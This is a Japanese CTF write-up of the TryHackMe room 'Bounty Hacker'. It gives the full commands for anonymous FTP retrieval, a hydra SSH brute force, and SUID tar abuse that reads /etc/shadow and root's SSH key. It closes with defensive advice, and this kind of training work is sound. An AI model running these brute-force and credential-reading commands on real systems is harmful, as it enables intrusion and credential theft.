# Bounty Hacker - TryHackMe Writeup

- **実施日**: 2027-01-02
- **難易度**: Easy
- **ジャンル**: Linux / Web / FTP / Privilege Escalation
- **対象環境**: Linux (Ubuntu), vsFTPd 3.0.5, OpenSSH 8.2p1, Apache 2.4.41
- **使用ツール**: nmap, curl, gobuster, hydra, john, tar (GTFOBins)

## 1. 概要・ターゲット情報

無料ルーム「Bounty Hacker」の演習記録。Cowboy Bebopをテーマにしたマシンで、匿名FTPから得たクレデンシャルでSSHに侵入し、SUIDが付与された `tar` コマンドを悪用してroot権限相当のファイル読み取りを行い、フラグを取得した。

- **ターゲット IP**: `<TARGET_IP>`
- **開放ポート・確認したサービス**:
  - `21/tcp`: FTP (vsFTPd 3.0.5, 匿名ログイン許可)
  - `22/tcp`: SSH (OpenSSH 8.2p1 Ubuntu)
  - `80/tcp`: HTTP (Apache 2.4.41)
- **確認した主なパス**:
  - `/images/`: 画像ディレクトリ（ディレクトリリスティング許可）
  - `/javascript/`: JSディレクトリ（ディレクトリリスティング許可）
  - `/index.html`: キャラクターのセリフのみのトップページ

## 2. 攻略フロー（思考プロセスと手順）

### 偵察（Reconnaissance）

まず `nmap` でサービスとバージョンを確認した。

```bash
nmap -sC -sV <TARGET_IP>
```

FTPで匿名ログインが許可されていること（`ftp-anon`スクリプトの結果）と、`ftp-syst`の`STAT`出力にNAT変換後と思われる内部IPが含まれていることを確認した。この内部IPの存在が、後のFTPデータコネクションのトラブルシュートに重要な手がかりとなった。

### 列挙（Enumeration）

**FTPのデータコネクション問題の切り分け**

匿名ログイン自体は成功するが、PASV/EPSVモードでは一覧取得時に`550 Permission denied`が返り失敗した。アクティブモード（PORT/EPRT）でも、クライアント側のNAT変換後アドレスをそのまま使おうとしてbindに失敗するなど、双方向で難航した。

仮説: サーバー側からクライアントを見たときの送信元IP（`ftp-syst`で判明したアドレス）を明示的にEPRTのオプションとして渡せば、アクティブモードのデータコネクションが成立するのではないか。

```bash
curl -v --disable-epsv --ftp-port <対象のNAT変換後IP> ftp://anonymous:anonymous@<TARGET_IP>/
```

この仮説通り、EPRTコマンドが通り、ディレクトリ一覧の取得に成功した。FTPがNAT越しの環境ではクライアント側から明示的に送信元IPを指定する必要がある、という典型的な詰まりどころだった。

**FTP内のファイル確認**

一覧から2つの平文ファイルを発見し、ダウンロードして内容を確認した。

```bash
curl -v --disable-epsv --ftp-port <対象のNAT変換後IP> ftp://anonymous:anonymous@<TARGET_IP>/task.txt -o task.txt
curl -v --disable-epsv --ftp-port <対象のNAT変換後IP> ftp://anonymous:anonymous@<TARGET_IP>/locks.txt -o locks.txt
```

- `task.txt`: 作中キャラクターのメモで、末尾の署名からユーザー名の手がかりが得られた。
- `locks.txt`: 組織名をもじったパスワード候補が複数行並ぶ、ブルートフォース用の辞書と推測できる内容だった。

**Webサイトの列挙**

並行して80番ポートも `gobuster` でディレクトリ列挙を行った。

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/dirb/wordlists/big.txt -x php,txt,html,bak
```

`.htaccess`系は403で保護されていたが、`images/`と`javascript/`にディレクトリリスティングが存在することを確認した。`index.html`はストーリー上のセリフのみで、直接的な攻撃の糸口にはならなかった（ただし `images/` 配下の画像はステガノグラフィー調査の候補として保留）。

### 初期侵入（Initial Access）

`task.txt`の署名から得たユーザー名候補と、`locks.txt`のパスワード辞書を使い、SSHに対してオンラインブルートフォースを試みた。

```bash
hydra -l <REDACTED_USERNAME> -P locks.txt ssh://<TARGET_IP>
```

1回の試行でクレデンシャルがヒットし、SSHログインに成功した。

```bash
ssh <REDACTED_USERNAME>@<TARGET_IP>
```

### 権限昇格（Privilege Escalation）

ログイン後、まず権限昇格の定石として `sudo -l` を確認したが、許可されたコマンドは無かった。

```bash
id
sudo -l
```

次にSUIDビットが付与されたファイルを洗い出した。

```bash
find / -perm -4000 -type f 2>/dev/null
```

通常SUIDが付くことのない `/bin/tar` にSUIDビットが立っていることを発見した。

```bash
ls -la /bin/tar
```

GTFOBinsに載っている標準的な「execで新規シェルを起動する」手法を試したが、シェルは起動するもののuid/gidが変わらず、権限昇格には至らなかった。

```bash
/bin/tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

`/proc/self/status` の `NoNewPrivs` も `0` であり、execでの権限昇格を妨げる既知の制限は見当たらなかったため、別のアプローチに切り替えた。仮説として、「execでの新規プロセス起動」は想定通りに動かなくても、「tarコマンド自体のファイル読み書き操作」はSUID(root)のまま行われているのではないかと考え、アーカイブ化と展開を試した。

```bash
cd /tmp
/bin/tar -cvf shadow.tar /etc/shadow
/bin/tar -xvf shadow.tar
cat etc/shadow
```

展開後のファイルは権限が引き継がれ読めなかったが、`-O`オプションで標準出力に直接流すことで、ファイルシステムの権限チェックを回避して中身を読むことに成功した。

```bash
/bin/tar -xOf shadow.tar etc/shadow
```

これにより `/etc/shadow` の中身（rootのハッシュを含む）が読み取れることを確認し、同じ手法で `/root/` 配下のファイル（`.bash_history`や`.ssh/id_rsa`など）も読み取れることを確認した。

補足: `.bash_history` からは、過去にSUID化されたスクリプトが作成・削除された形跡や、削除済みの手がかりファイルの存在など、出題者が意図したであろう別ルートの痕跡も見つかった。今回はこちらを深追いせず、tarでの直接読み取りを最終手段として採用した。

### フラグの取得（Flag Capture）

rootしか読めないはずのユーザーフラグ・ルートフラグも、同じ `tar -xOf` の手法でそのまま読み取ることができた。

```bash
/bin/tar -xOf rootdir.tar root/root.txt
```

```text
user.txt: THM{********}
root.txt: THM{********}
```

## 3. まとめ・学び

- **SUID付きバイナリの悪用はexecだけではない**: GTFOBinsの標準的な手法（execでシェルを奪う）が効かない場合でも、対象バイナリが「ファイルの読み書き」を行うタイプ（tar, zip, cpなど）であれば、アーカイブ化・展開・`-O`で標準出力に流すといった読み取り系の操作自体がSUID権限のまま実行される場合がある。execに固執せず、バイナリ本来の機能（読み書き）で目的を達成できないか考えるのが有効。
- **FTPのNAT越え問題の切り分け手順**: PASV/EPSV失敗時は、まずサーバー側から見えている送信元IP(`STAT`コマンドの結果など)を確認し、アクティブモードでそのIPを明示指定することで解決できる場合がある。

## 4. 防御側の視点

- **SUIDビットの定期監査**: `tar`のような本来SUID不要なバイナリにSUIDが付与されていないか、`find / -perm -4000`等で定期的に棚卸しすべき。設定ミスや作業後の消し忘れが典型的な侵入経路になる。
- **FTP匿名ログインの無効化**: 匿名ログインを許可する必要がない場合は無効化し、許可する場合もアップロード/読み取り範囲を最小限にすべき。
- **パスワードの使い回し・推測可能な辞書的パスワードの禁止**: 組織名をもじった推測しやすいパスワードパターンは、オンラインブルートフォースの格好の標的になる。パスワードポリシーの強化やfail2ban等によるログイン試行制限が有効。

## 5. コミット・プッシュ前の確認

- [x] 無料ルームである
- [x] フラグ、パスワード、小問の答えがマスクされている（コード、出力例、スクリプト内も含む）
- [x] ターゲット IP やホスト名がプレースホルダーになっている
- [x] 自分の環境の IP、ホスト名、トークンが含まれていない
- [x] ファイル名とメタ情報（実施日・難易度など）が埋まっている
